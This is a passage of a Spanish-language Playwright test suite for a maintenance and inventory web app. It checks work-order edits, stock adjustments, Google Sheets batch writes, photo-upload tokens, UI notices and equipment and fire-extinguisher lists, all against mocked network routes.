      const fila = c => [{ codigo: 'FIL', nombre: 'Filtro de aire', cantidad: c, unidades: 'und', costoUnitario: '1000' }];
      allOrdenes = [
        { id: 'E1', NumeroOrden: 'OT-E', Title: 'Cambio de filtros', Equipo: 'CB1', Estado: 'Cerrada', FechaCierre: _isoLocal(new Date()),
          repuestos: fila('3'), insumos: [], tareas: [], servicios: [] },
        { id: 'A1', NumeroOrden: 'OT-ABIERTA', Title: 'Abierta', Equipo: 'CB1', Estado: 'Pendiente',
          repuestos: fila('1'), insumos: [], tareas: [], servicios: [] },
      ];
      const out = { inicio: await stock() };
      await editar('E1', () => cantidad('4'));
      out.sube = await stock(); out.msgSube = document.getElementById('alertEditor').textContent;
      await editar('E1', () => cantidad('2'));
      out.baja = await stock(); out.msgBaja = document.getElementById('alertEditor').textContent;
      await editar('E1', () => { document.getElementById('e_descripcion').value = 'Cambio de filtros (revisada)'; });
      out.soloTexto = await stock();
      await editar('A1', () => cantidad('5'));
      out.abierta = await stock();
      // "Cerrar orden" en el editor de una orden que ya quedó cerrada (la
      // marcaron "Realizada" mientras el editor seguía abierto): de 2 a 3, sale 1.
      abrirModalCompletar('E1'); cantidad('3');
      document.getElementById('mFechaEjecucion').value = _isoLocal(new Date());
      document.getElementById('mEjecutadoPor').value = 'Ana Prueba';
      document.getElementById('mObsCierre').value = 'Cambio de filtros';
      await guardarCierre();
      out.cierre = await stock(); out.msgCierre = document.getElementById('alertEditor').textContent;
      // "Descuentos pendientes" resta lo devuelto: si la orden dijera 4 sin
      // que se moviera el inventario, faltaría 1 (salieron 3 + 1 + 1, volvieron 2).
      allOrdenes[0].repuestos = fila('4');
      out.pendientes = (await _calcularDescuentosPendientes('2026-01-01')).map(x => x.numeroOrden + ':' + x.faltante).join(',');
      return out;
    });
    const movs = fake.hoja(invId, 'Movimientos').filter(f => f[6] === 'OT-E').map(f => f[2] + ':' + f[3]).join(',');
    check('Orden ya cerrada: subir un repuesto de 3 a 4 descuenta 1 más del inventario y lo dice',
      r.inicio === 7 && r.sube === 6 && /Se descontó lo agregado: Filtro de aire \(1\)/.test(r.msgSube), r);
    check('Orden ya cerrada: bajarlo de 4 a 2 devuelve 2 al inventario',
      r.baja === 8 && /Se devolvió al inventario lo quitado: Filtro de aire \(2\)/.test(r.msgBaja), r);
    check('Orden ya cerrada: cambiar solo el texto no mueve el inventario; una orden abierta tampoco (descuenta al cerrarse)',
      r.soloTexto === 8 && r.abierta === 8, r);
    check('Orden ya cerrada: "Cerrar orden" otra vez desde el editor ajusta solo la diferencia (de 2 a 3, sale 1)',
      r.cierre === 7 && /Se descontó lo agregado: Filtro de aire \(1\)/.test(r.msgCierre) && movs === 'SALIDA:3,SALIDA:1,INGRESO:2,SALIDA:1', { r, movs });
    check('Descuentos pendientes resta lo devuelto por editar una orden cerrada', r.pendientes === 'OT-E:1', r.pendientes);
    check('Ajuste por edición: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }

  // 17) A8: la actualización en lote solo escribe las filas que cambian
  {
    const escrituras = [];
    const { ctx, p } = await nuevaPagina(b, {
      '**/sheets/v4/**': route => {
        const rq = route.request(); const u = decodeURIComponent(rq.url());
        if (rq.method() !== 'GET') { escrituras.push(rq.method() + ' ' + u.replace(/^.*spreadsheets\/[^/:]+/, '') + ' ' + (rq.postData() || '')); return route.fulfill({ status: 200, contentType: 'application/json', body: '{}' }); }
        if (/HorasEquipos!A:ZZ/.test(u)) return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ values: [['Equipo', 'HorasActuales'], ['CA1', '10'], ['CA2', '20'], ['CA3', '30']] }) });
        return route.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[]}' });
      },
    });
    await p.evaluate(async () => {
      googleAccessToken = 'SESS'; window.asegurarHoja = async () => ['Equipo', 'HorasActuales'];
      await _actualizarFilasPorClaveEnLote('HorasEquipos', ['Equipo', 'HorasActuales'], 'Equipo', { CA2: { HorasActuales: '25' }, CA9: { HorasActuales: '1' } });
    });
    const lote = escrituras.find(e => /values:batchUpdate/.test(e)) || '';
    check('A8: lote escribe solo la fila que cambió y anexa la nueva', escrituras.length === 2 && /HorasEquipos!A3:B3/.test(lote) && !/CA1|CA3/.test(lote) && escrituras.some(e => /:append/.test(e) && /CA9/.test(e)), escrituras);
    await ctx.close();
  }

  // 18) C1: el script de fotos recibe el pase en cada operación
  {
    const alScript = [];
    let paseInvalidoUnaVez = true, pedidosDePase = 0;
    const { ctx, p } = await nuevaPagina(b, {
      '**/foto?id=*': r => r.fulfill({ status: 503, body: '' }),
      '**/pase-fotos': r => { pedidosDePase++; return r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, pase: 'PASE' + pedidosDePase, exp: Math.floor(Date.now() / 1000) + 3600 }) }); },
      'https://script.google.com/macros/s/fake-apps/**': route => {
        const rq = route.request();
        alScript.push(rq.method() === 'GET' ? rq.url() : JSON.parse(rq.postData() || '{}'));
        if (rq.method() === 'POST' && paseInvalidoUnaVez) { paseInvalidoUnaVez = false; return route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":false,"paseInvalido":true}' }); }
        return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, mimeType: 'image/jpeg', base64: JPG_B64, driveFileId: 'NUEVA' }) });
      },
    });
    const r = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake-apps/exec';
      const subida = await (await _postScriptFotos({ accion: 'subirFoto', tipo: 'orden', base64: 'AA==' })).json();
      _fotosProxyPausaHasta = 0;
      const foto = await _obtenerDataUrlFoto('FOTOIDXXXXXXXXXXZ9');
      return { subida, foto: foto.startsWith('data:image') };
    });
    const posts = alScript.filter(x => typeof x === 'object');
    const gets = alScript.filter(x => typeof x === 'string');
    check('C1: al subir, el script recibe el pase; si venció, se pide otro y se reintenta', r.subida.ok && posts.length === 2
      && posts[0].pase === 'PASE1' && posts[1].pase === 'PASE2' && pedidosDePase === 2, { posts: posts.map(x => x.pase), pedidosDePase });
    check('C1: al leer una foto por el script, va el pase en la dirección', r.foto && gets.length === 1 && new URL(gets[0]).searchParams.get('pase') === 'PASE2', gets);
    await ctx.close();
  }
  {
    // Proxy publicado sin /pase-fotos: se sigue sin pase (los scripts viejos no lo piden).
    const alScript = [];
    const { ctx, p } = await nuevaPagina(b, {
      '**/pase-fotos': r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }),
      'https://script.google.com/macros/s/fake-apps/**': route => { alScript.push(JSON.parse(route.request().postData() || '{}')); return route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}' }); },
    });
    const ok = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake-apps/exec';
      return (await (await _postScriptFotos({ accion: 'eliminarFoto', driveFileId: 'X' })).json()).ok;
    });
    check('C1: con el proxy viejo las fotos siguen funcionando (sin pase)', ok && alScript.length === 1 && !('pase' in alScript[0]), alScript);
    await ctx.close();
  }

  // 19) Bajos (B1–B18)
  {
    const { ctx, p, errs } = await nuevaPagina(b);
    // Diagnóstico: si la página navega a mitad de la prueba, decir a dónde y
    // en qué paso iba (el paso queda en sessionStorage, que sobrevive).
    const navegaciones = [];
    p.on('framenavigated', f => { if (f === p.mainFrame()) navegaciones.push(f.url()); });
    p.on('console', m => { if (m.type() === 'error' || m.type() === 'warning') navegaciones.push('console.' + m.type() + ': ' + m.text().slice(0, 200)); });
    const cdp = await ctx.newCDPSession(p);
    await cdp.send('Page.enable'); await cdp.send('Runtime.enable');
    for (const ev of ['Page.frameRequestedNavigation', 'Page.frameStartedLoading', 'Page.frameNavigated', 'Page.navigatedWithinDocument', 'Runtime.executionContextDestroyed', 'Runtime.executionContextsCleared', 'Inspector.targetCrashed', 'Page.javascriptDialogOpening']) {
      cdp.on(ev, d => navegaciones.push(new Date().toISOString().slice(11, 23) + ' ' + ev + ' ' + JSON.stringify(d).slice(0, 220)));
    }
    // P-01: esta prueba fallaba de vez en cuando solo en GitHub ("Execution
    // context was destroyed"): el contexto de la página se perdía justo al
    // devolver el resultado, sin una navegación registrada. Ahora se espera a
    // que la página quede quieta (service worker activo y red en calma) antes
    // de empezar y, si aun así se pierde el contexto, se recarga y se repite
    // una vez, dejando el diagnóstico en el registro.
    const pasos = async () => {
      const out = {};
      const paso = n => { try { sessionStorage.setItem('__paso', n); } catch (_) {} };
      paso('1: Login: fondo claro de la app con la marca de agua subiendo');
      // Login: fondo claro de la app con la marca de agua subiendo
      const marca = document.querySelector('#loginOverlay .login-marca');
      out.loginFondo = !!marca && getComputedStyle(marca).animationName === 'loginMarcaSube'
        && /url\("data:image\/png/.test(getComputedStyle(marca).backgroundImage)
        && getComputedStyle(document.getElementById('loginOverlay')).backgroundColor === 'rgb(246, 248, 251)';
      paso('2: Avisos de la app en vez de la ventanita del navegador');
      // Avisos de la app en vez de la ventanita del navegador
      const setTimeoutOriginal = window.setTimeout, esperas = [];
      window.setTimeout = (fn, ms, ...resto) => { esperas.push(ms); return setTimeoutOriginal(fn, ms, ...resto); };
      try { alert('✅ Orden guardada correctamente.'); alert('❌ Contraseña incorrecta.'); alert('Solo un administrador puede hacer esto.'); }
      finally { window.setTimeout = setTimeoutOriginal; }
      out.avisos = [...document.querySelectorAll('#avisos .aviso')].map(a => a.className.replace('aviso ', '') + ':' + a.querySelector('.aviso-texto').textContent).join(' | ');
      out.avisoTamano = getComputedStyle(document.querySelector('#avisos .aviso')).fontSize;
      out.avisoEsperas = esperas.join(',');
      document.querySelectorAll('#avisos .aviso-cerrar').forEach(b => b.click());
      paso('3: Rol junto al nombre');
      // Rol junto al nombre
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; _aplicarRolUI();
      out.rol = document.getElementById('userRol').hidden ? '' : document.getElementById('userRol').textContent;
      usuarioRol = 'operario'; _aplicarRolUI(); out.rolOperario = document.getElementById('userRol').textContent;
      googleAccessToken = null; usuarioRol = 'operario'; _aplicarRolUI();
      paso('4: Listas vacías: mensaje claro y "Quitar filtros" en la lista ');
      // Listas vacías: mensaje claro y "Quitar filtros" en la lista con filtros
      allOrdenes = []; renderPendientes();
      out.vacioPend = document.querySelector('#pendientesContainer .vacio-titulo, .panel .vacio-titulo')?.textContent || '';
      allOrdenes = [{ id: 'X1', NumeroOrden: 'OT-1', Estado: 'Pendiente', Title: 'a' }];
      document.getElementById('filtroTexto').value = 'zzz'; filtrarOrdenes();
      const vacioLista = document.querySelector('#listaContainer .vacio-titulo')?.textContent || '';
      document.querySelector('#listaContainer .empty-state button').click();
      out.vacioLista = vacioLista + ' → ' + document.getElementById('filtroTexto').value + ' → ' + document.querySelectorAll('#listaContainer .order-item').length;
      allOrdenes = []; filtrarOrdenes();
      paso('5: Pantalla de carga: se quita sola al terminar de arrancar');
      // Pantalla de carga: se quita sola al terminar de arrancar
      const carga = document.getElementById('pantallaCarga');
      out.cargaFuera = !carga || carga.classList.contains('oculta');
      paso('6: Saludo de Inicio con el primer nombre y las pendientes de la');
      // Saludo de Inicio con el primer nombre y las pendientes de la sede
      googleAccessToken = 'SESS.x'; currentUser = { name: 'ANA PÉREZ', initials: 'AP' }; operacionAutenticada = true;
      allOrdenes = [{ Estado: 'Pendiente', Prioridad: 'Urgente' }, { Estado: 'En ejecución' }, { Estado: 'Cerrada' }];
      renderSaludoInicio();
      out.saludo = document.getElementById('saludoInicio').innerText;
      operacionAutenticada = false; renderSaludoInicio();
      out.saludoSinSede = document.getElementById('saludoInicio').innerText;
      googleAccessToken = null; allOrdenes = [];
      paso('7: B17: números como los escribe una persona');
      // B17: números como los escribe una persona
      out.numeros = ['12', '-40', '0.75', '.5'].every(_esNumeroDecimal) && !['0x10', '1e5', 'Infinity', '', '1,5', '-'].some(_esNumeroDecimal);
      paso('8: B16: dinero escrito a mano en Proyectos');
      // B16: dinero escrito a mano en Proyectos
      out.dinero = [proyDineroEscrito('1.500'), proyDineroEscrito('25.000'), proyDineroEscrito('$ 1.500.000'), proyDineroEscrito('12345678.912'), proyDineroEscrito('1.5')];
      paso('9: B1: el filtro trae solo los estados de hoy, y agrega los vie');
      // B1: el filtro trae solo los estados de hoy, y agrega los viejos que existan
      const sel = document.getElementById('filtroEstado');
      out.estadosBase = [...sel.options].map(o => o.value).join(',');
      allOrdenes = [{ NumeroOrden: 'X1', Estado: 'Aprobada' }, { NumeroOrden: 'X2', Estado: 'Pendiente' }];
      _completarFiltroEstado();
      out.estadosConViejos = [...sel.options].map(o => o.value).join(',');
      allOrdenes = [];
      paso('10: B5: título y barra del navegador según el tema');
      // B5: título y barra del navegador según el tema
      out.titulo = document.title;
      alternarTema(); out.barraOscura = document.querySelector('meta[name="theme-color"]').content;
      paso('11: B4: el documento impreso trae la paleta clara, aun con la ap');
      // B4: el documento impreso trae la paleta clara, aun con la app en oscuro
      _mostrarDocumentoEnVisor(_conPaletaDePapel('<html><head><title>T</title><style>h1{color:var(--brand)}</style></head><body><h1 id="tituloDoc">x</h1></body></html>'));
      out.colorDoc = getComputedStyle(document.getElementById('tituloDoc')).color;
      out.fondoDoc = getComputedStyle(document.querySelector('.visor-doc-hoja')).backgroundColor;
      document.querySelector('.visor-doc [data-accion="cerrar"]').click();
      alternarTema(); out.barraClara = document.querySelector('meta[name="theme-color"]').content;
      paso('12: B3: un guardado anterior dejó el aviso en verde; el siguient');
      // B3: un guardado anterior dejó el aviso en verde; el siguiente error sale en rojo
      const msg = document.getElementById('rc_msg'); msg.style.color = '#15803d';
      await guardarReporteCompresor();
      out.colorError = msg.style.color;
      paso('13: B11: aviso de rango recortado');
      // B11: aviso de rango recortado
      out.recorte = !!_avisoRangoRecortado(['2026-01-01'], '2026-03-01', 45) && !_avisoRangoRecortado(['2026-03-01'], '2026-03-01', 45);
      paso('14: B10: actividades realizadas por turno');
      // B10: actividades realizadas por turno
      window.asegurarHoja = async (n, cols) => cols;
      window.leerHojaGenericaCacheada = async () => [
        { Fecha: '2026-10-10', TurnoId: 't1', ActividadId: 'a1', Realizado: 'SI' },
        { Fecha: '2026-10-10', TurnoId: 't1', ActividadId: 'a2', Realizado: 'NO' },
      ];
      const cumpl = await _leerCumplimientoTurnosCronograma();
      out.realizadas = cumpl.cumplido['2026-10-10|t1'] === true && cumpl.realizadas['2026-10-10|t1'].has('a1') && !cumpl.realizadas['2026-10-10|t1'].has('a2');
      paso('15: B9: el stock para pantalla se reutiliza y se borra al escrib');
      // B9: el stock para pantalla se reutiliza y se borra al escribir
      let lecturas = 0;
      window.obtenerStockInventarioDirecto = async () => { lecturas++; return [{ codigo: 'A', nombre: 'A' }]; };
      await _stockInventarioParaPantalla('zipaquira'); await _stockInventarioParaPantalla('zipaquira');
      const antes = lecturas;
      _invalidarStockPantalla(); await _stockInventarioParaPantalla('zipaquira');
      out.cacheStock = [antes, lecturas];
      paso('16: B15: la limpieza de caché muestra la descripción de la orden');
      // B15: la limpieza de caché muestra la descripción de la orden
      let textoPrompt = '';
      window.pedirDatos = async o => { textoPrompt = JSON.stringify(o.campos); return null; };
      localStorage.setItem(LS_KEY, JSON.stringify([{ NumeroOrden: 'OT-9', Equipo: 'CA', Estado: 'Pendiente', Title: 'Cambiar filtro de aceite' }]));
      await limpiarCacheLocal();
      out.cacheConDescripcion = /Cambiar filtro de aceite/.test(textoPrompt);
      localStorage.removeItem(LS_KEY);
      paso('17: B12/B18: la lista de operarios sale de la hoja; la primera v');
      // B12/B18: la lista de operarios sale de la hoja; la primera vez se llena con los registros
      usuarioRol = 'admin';
      const hoja = [];
      window._leerHojaGenerica = async n => n === 'OperariosPlanta' ? hoja.map((f, i) => ({ _row: i + 2, Nombre: f[0], Activo: f[1] }))
        : n === 'CronogramaRegistros' ? [{ OperariosRealizaron: 'Ana Uno, Beto  Dos' }, { OperariosRealizaron: 'Ana Uno' }]
        : n === 'ObservacionesOperarios' ? [{ Operario: 'Caro Tres' }] : [];
      window.appendHoja = async (n, filas) => { if (n === 'OperariosPlanta') hoja.push(...filas); };
      // Aquí solo se mira el llenado inicial; las altas y bajas de la sede
      // (AJUSTES_OPERARIOS_PLANTA) tienen su propia prueba.
      const ajustesSede = AJUSTES_OPERARIOS_PLANTA[operacionActual]; delete AJUSTES_OPERARIOS_PLANTA[operacionActual];
      await cargarOperariosPlanta(true);
      if (ajustesSede) AJUSTES_OPERARIOS_PLANTA[operacionActual] = ajustesSede;
      out.operarios = operariosPlantaActivos().join(',');
      document.body.insertAdjacentHTML('beforeend', '<div id="cronModalOperariosLista"></div>');
      await _pintarOperariosModalCronograma();
      out.casillas = document.querySelectorAll('.cronOpChk').length;
      let cuerpoQuitar = null;
      const fetchOriginal = window.fetch;
      window.fetch = async (url, init) => { if (String(url).includes('values:batchUpdate')) { cuerpoQuitar = JSON.parse(init.body); return new Response('{}'); } return fetchOriginal(url, init); };
      await _marcarOperarioPlanta('Beto Dos', false);
      window.fetch = fetchOriginal;
      out.quitar = cuerpoQuitar && cuerpoQuitar.data.length === 1 && cuerpoQuitar.data[0].range === 'OperariosPlanta!B3' && cuerpoQuitar.data[0].values[0][0] === 'NO';
      out.listaFija = typeof OPERARIOS_ZIPAQUIRA;
      paso('18: B14: el inventario completa solo los encabezados que faltan');
      // B14: el inventario completa solo los encabezados que faltan
      const escritos = [];
      window.fetch = async (url, init) => {
        url = decodeURIComponent(String(url));
        if (init && init.method === 'PUT') { escritos.push({ url, body: JSON.parse(init.body) }); return new Response('{}'); }
        return new Response(JSON.stringify({ values: [['Codigo', 'Nombre']] }));
      };
      await _invAsegurarHoja('INV', 'Productos', ['Codigo', 'Nombre', 'Unidad']);
      window.fetch = fetchOriginal;
      out.encabezados = escritos.length === 1 && /Productos!C1:C1/.test(escritos[0].url) && JSON.stringify(escritos[0].body.values) === '[["Unidad"]]';
      paso('19: B14: al editar una orden, primero se agregan las filas nueva');
      // B14: al editar una orden, primero se agregan las filas nuevas y después se borran las viejas
      const pasos = [];
      window.appendHoja = async n => { pasos.push('agregar ' + n); };
      window.fetch = async (url, init) => {
        url = decodeURIComponent(String(url));
        if (url.endsWith(':batchUpdate')) { pasos.push('borrar ' + JSON.parse(init.body).requests.length); return new Response('{}'); }
        if (url.includes('fields=sheets.properties')) return new Response(JSON.stringify({ sheets: [{ properties: { title: 'Tareas', sheetId: 7 } }] }));
        if (url.includes('Tareas!A:A')) return new Response(JSON.stringify({ values: [['NumeroOrden'], ['OT-B14'], ['OT-B14']] }));
        if (url.includes('Ordenes!A:A')) return new Response(JSON.stringify({ values: [['NumeroOrden'], ['OT-B14']] }));
        if (init && init.method === 'PUT') return new Response('{}');
        return new Response(JSON.stringify({ values: [['OT-B14']] }));
      };
      try { await actualizarOrdenEnSheets('OT-B14', { tareas: [{ descripcion: 'x' }] }); } catch (e) { pasos.push('error ' + e.message); }
      window.fetch = fetchOriginal;
      out.pasosOrden = pasos.join(' | ');
      paso('20: Hoja de Vida: "Otros equipos" con la lista fija de Zipaquirá');
      // Hoja de Vida: "Otros equipos" con la lista fija de Zipaquirá y los registrados
      window._listaEquiposSeguridad = async () => [{ Codificacion: 'EXT-1', Equipo: 'EXTINTOR' }];
      window._leerFilaHVD = async () => null;
      let historialDe = null; window._renderHistorialOrdenesEquipo = e => { historialDe = e; };
      hvdCambiarModo('seguridad');
      await new Promise(x => setTimeout(x, 50));
      const listaHvd = [...document.querySelectorAll('#hvdListaEquipos > div')].map(d => d.innerText.trim());
      await hvdSeleccionarEquipo('Arnés de cuerpo completo 1');
      const camposArnes = [...document.querySelectorAll('#hvdContenido .field label')].map(l => l.textContent);
      await hvdSeleccionarEquipo('Tie off 2');
      out.otrosEquipos = {
        pestana: document.getElementById('hvdTabSeguridad').textContent,
        lista: listaHvd.filter(x => !/^Extintor/.test(x)).join(' | '),
        sinVoltaje: camposArnes.includes('Marca') && !camposArnes.some(c => /Voltaje|RPM|Potencia/.test(c)),
        historialDe,
        aviso: /dado de baja/.test(document.getElementById('hvdContenido').innerText),
      };
      paso('21: Extintores: recargas (la última hace más de un año → vencida');
      // Extintores: recargas (la última hace más de un año → vencida) y agregar una
      const filasRecarga = [{ Codigo: 'REC-0001', Equipo: 'Extintor C4', FechaRecarga: '2024-01-10', RegistradoPor: 'X' }];
      window.leerHojaGenericaCacheada = async n => n === 'RecargasExtintores' ? filasRecarga.slice() : [];
      const anexadasRecarga = []; window.appendHoja = async (n, filas) => { anexadasRecarga.push([n, filas]); };
      hvdCambiarModo('operacion'); hvdCambiarModo('seguridad');
      await new Promise(x => setTimeout(x, 50));
      const itemC4 = [...document.querySelectorAll('#hvdListaEquipos > div')].find(d => /Extintor C4\b/.test(d.innerText));
      await hvdSeleccionarEquipo('Extintor C4');
      await new Promise(x => setTimeout(x, 50));
      const recargaChip = document.querySelector('#hvdRecargas .hvd-recargas-cab .hvd-recarga')?.textContent || '';
      document.getElementById('hvdRecargaFecha').value = '2026-01-05';
      document.getElementById('hvdRecargaObs').value = 'Proveedor';
      await agregarRecargaExtintor();
      const fila = anexadasRecarga[0] && anexadasRecarga[0][1][0];
      out.extintores = {
        lista: listaHvd.filter(x => /^Extintor/.test(x)).join(),
        vencidaEnLista: /Recarga vencida/.test(itemC4?.innerText || ''),
        recargaChip,
        anexada: fila ? [anexadasRecarga[0][0], fila[1], fila[2], fila[3]].join(',') : '',
      };
      hvdCambiarModo('operacion');
      paso('22: Órdenes: los "Otros equipos" se pueden elegir (sin los de ba');
      // Órdenes: los "Otros equipos" se pueden elegir (sin los de baja)
      inicializarCampoEquipo();
      const grupoOtros = [...document.querySelectorAll('#f_equipo optgroup')].find(g => g.label === 'Otros equipos');
      const opcionesOtros = grupoOtros ? [...grupoOtros.querySelectorAll('option')].map(o => o.value) : [];
      out.ordenOtros = { cantidad: opcionesOtros.length, hidro: opcionesOtros.includes('Hidrolavadora'), extintor: opcionesOtros.includes('Extintor C18') && !opcionesOtros.some(x => /Extintor (CO2|multi)/.test(x)), deBaja: opcionesOtros.includes('Tie off 2') };
      paso('24: Menú: con la lista de sedes recogida se ofrece "Cambiar de s');
      // Menú: con la lista de sedes recogida se ofrece "Cambiar de sede", que la despliega
      operacionAutenticada = true; sidebarGrupoExpandido.operaciones = false; renderSidebarOperaciones();
      const menu = () => document.getElementById('sidebarOperaciones').innerText;
      out.cambiarSedeVisible = /Cambiar de sede/.test(menu()) && _sidebarClavesVisibles('operaciones').length === 1;
      const renglonSede = document.querySelector('#sidebarOperaciones [data-grupo="operaciones"]');
      const otrasSedes = () => document.querySelectorAll('#sidebarOperaciones [data-onclick^="seleccionarOperacion"]').length;
      out.cambiarSedeVisible = out.cambiarSedeVisible && otrasSedes() === 0;
      paso('24b: antes del clic en ' + (renglonSede ? renglonSede.outerHTML.slice(0, 80) : 'nada'));
      renglonSede.click();
      paso('24c: después del clic');
      out.cambiarSedeDespliega = otrasSedes() === Object.keys(OPERACIONES).length - 1 && document.querySelector('#sidebarOperaciones [data-grupo="operaciones"]').getAttribute('aria-expanded') === 'true';
      paso('25: devolviendo el resultado');
      return out;
    };
    const pageQuieta = async () => {
      await p.waitForLoadState('networkidle', { timeout: 10000 }).catch(() => {});
      await p.evaluate(() => Promise.race([navigator.serviceWorker ? navigator.serviceWorker.ready.then(() => true) : true, new Promise(x => setTimeout(() => x(false), 5000))])).catch(() => {});
      await p.waitForTimeout(300);
    };
    let r;
    for (let intento = 1; ; intento++) {
      try {
        await pageQuieta();
        r = await p.evaluate(pasos);
        break;
      } catch (e) {
        await p.waitForLoadState('load').catch(() => {});
        const ultimo = await p.evaluate(() => sessionStorage.getItem('__paso')).catch(x => 'no se pudo leer: ' + x.message);
        console.log('DIAGNÓSTICO — último paso antes de navegar:', ultimo);
        console.log('DIAGNÓSTICO — navegaciones y avisos:', JSON.stringify(navegaciones, null, 1));
        if (intento === 1 && /Execution context was destroyed/.test(e.message)) { console.log('Bajos: se perdió el contexto de la página; se recarga y se repite una vez.'); await p.reload({ waitUntil: 'load' }); continue; }
        throw e;
      }
    }
    check('B17: los números solo aceptan dígitos con punto (y el menos)', r.numeros);
    check('B16: "1.500" escrito en Proyectos son mil quinientos', JSON.stringify(r.dinero) === '[1500,25000,1500000,12345678.912,1.5]', r.dinero);
    check('B1: el filtro de estados trae los de hoy y suma los viejos que existan', r.estadosBase === ',Pendiente,En ejecución,Cerrada' && r.estadosConViejos === ',Pendiente,En ejecución,Cerrada,Aprobada', r);
    check('B5: título sin "Microsoft 365" y barra del color del tema', /SolucionAIRE/.test(r.titulo) && !/Microsoft/.test(r.titulo) && r.barraOscura === '#1b212a' && r.barraClara === '#ffffff', r);
    check('B4: el documento impreso sale con los colores de la marca aun en modo oscuro', r.colorDoc === 'rgb(2, 69, 122)' && r.fondoDoc === 'rgb(255, 255, 255)', r);
    check('B3: después de un guardado bueno, el siguiente error sale en rojo', r.colorError === 'var(--danger)', r.colorError);
    check('B11: avisa cuando el rango de fechas se recorta', r.recorte);
    check('B10: cuenta qué actividades del turno se hicieron', r.realizadas);
    check('B9: el stock de pantalla se reutiliza y se vuelve a leer tras escribir', JSON.stringify(r.cacheStock) === '[1,2]', r.cacheStock);
    check('B15: limpiar caché muestra la descripción de la orden', r.cacheConDescripcion);
    check('B12/B18: operarios desde la hoja (se llena con los registros la primera vez)', r.operarios === 'Ana Uno,Beto Dos,Caro Tres' && r.casillas === 3 && r.listaFija === 'undefined', r);
    check('B18: quitar un operario lo deja inactivo sin borrar la fila', r.quitar, r);
    check('B14: el inventario completa solo los encabezados que faltan', r.encabezados);
    check('B14: al editar una orden se agrega antes de borrar', r.pasosOrden === 'agregar Tareas | borrar 2', r.pasosOrden);
    check('Menú: "Cambiar de sede" aparece con la lista recogida y la despliega', r.cambiarSedeVisible && r.cambiarSedeDespliega, r);
    check('Hoja de Vida: "Otros equipos" con los de Zipaquirá (un tie off de baja), los botiquines, las camillas y los registrados',
      r.otrosEquipos.pestana === 'Otros equipos'
      && r.otrosEquipos.lista === 'Hidrolavadora | Pulidora | Taladro | Arnés de cuerpo completo 1 | Arnés de cuerpo completo 2 | Tie off 1 | Tie off 2 De baja | Eslinga de restricción | Eslinga en Y 1 | Eslinga en Y 2 | Botiquín 1 | Botiquín 2 | Botiquín 3 | Camilla 1 | Camilla 2 | Camilla 3 | EXT-1 — EXTINTOR'
      && r.otrosEquipos.sinVoltaje && r.otrosEquipos.historialDe === 'Tie off 2' && r.otrosEquipos.aviso, r.otrosEquipos);
    check('Órdenes: se pueden elegir los "Otros equipos" (33, sin el tie off de baja)',
      r.ordenOtros.cantidad === 33 && r.ordenOtros.hidro && r.ordenOtros.extintor && !r.ordenOtros.deBaja, r.ordenOtros);
    check('Hoja de Vida: los 18 extintores con su codificación (C1 a C18) y sus recargas: avisa la vencida y se agregan fechas',
      r.extintores.lista === Array.from({ length: 18 }, (_, i) => 'Extintor C' + (i + 1)).join() && r.extintores.vencidaEnLista
      && /Recarga vencida desde/.test(r.extintores.recargaChip) && r.extintores.anexada === 'RecargasExtintores,Extintor C4,2026-01-05,Proveedor', r.extintores);
    check('Login: fondo claro con la marca de agua animada', r.loginFondo, r.loginFondo);
    check('Pantalla de carga: se quita sola al arrancar', r.cargaFuera);
    check('Avisos de la app con su color (bien, error, falta algo) y sin el emoji', r.avisos === 'exito:Orden guardada correctamente. | error:Contraseña incorrecta. | advertencia:Solo un administrador puede hacer esto.', r.avisos);
    check('Avisos: letra grande y 2 s más en pantalla (6 s un aviso corto, 9 s un error)', r.avisoTamano === '16px' && r.avisoEsperas === '6000,9000,6255', { tamano: r.avisoTamano, esperas: r.avisoEsperas });
    check('Rol junto al nombre en el encabezado', r.rol === 'Admin' && r.rolOperario === 'Operario', r);
    check('Listas vacías: mensaje claro y "Quitar filtros" que sí los quita', r.vacioPend === 'No hay órdenes pendientes' && r.vacioLista === 'No hay órdenes con esos filtros →  → 1', r);
    check('Inicio: saludo con el nombre, la fecha y la sede', /^Buen[oa]s (días|tardes|noches), Ana\b/.test(r.saludo) && /, \d+ de [a-z]+ · \S/i.test(r.saludo) && !/Elige/.test(r.saludo)
      && /Elige una operación/.test(r.saludoSinSede), { saludo: r.saludo, sinSede: r.saludoSinSede });
    check('Bajos: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Editar una orden de un equipo que ya no está en la lista (de baja): se conserva.
    // Va en su propia página y espera a que el editor termine lo que deja
    // programado (firmas, desplazamiento) antes de leer.
    const { ctx, p, errs } = await nuevaPagina(b);
    const editar = await p.evaluate(async () => {
      allOrdenes = [{ id: 'T9', NumeroOrden: 'OT-9', Equipo: 'Tie off 2', Estado: 'Pendiente', Title: 'Revisión', tareas: [], repuestos: [], insumos: [], servicios: [] }];
      abrirModalCompletar('T9');
      await new Promise(x => setTimeout(x, 400));
      return document.getElementById('e_equipo').value;
    });
    check('Órdenes: al editar una orden de un equipo que ya no está en la lista, el equipo se conserva', editar === 'Tie off 2' && errs.length === 0, { editar, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Zipaquirá 2 tiene su propia lista de equipos (ya no la general), con
    // sus 14 bombas de vacío
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(() => {
      const grupos = _gruposEquiposParaOrden('zipaquira2');
      const nombres = Object.values(grupos).flat();
      operacionActual = 'zipaquira2';
      const hvd = _listaEquiposPlanaSede();
      inicializarCampoEquipo();
      const enOrden = [...document.querySelectorAll('#f_equipo optgroup[label="Bombas de Vacío"] option')].map(o => o.value);
      inventarioOperacionActual = 'zipaquira2';
      invPoblarEquipos();
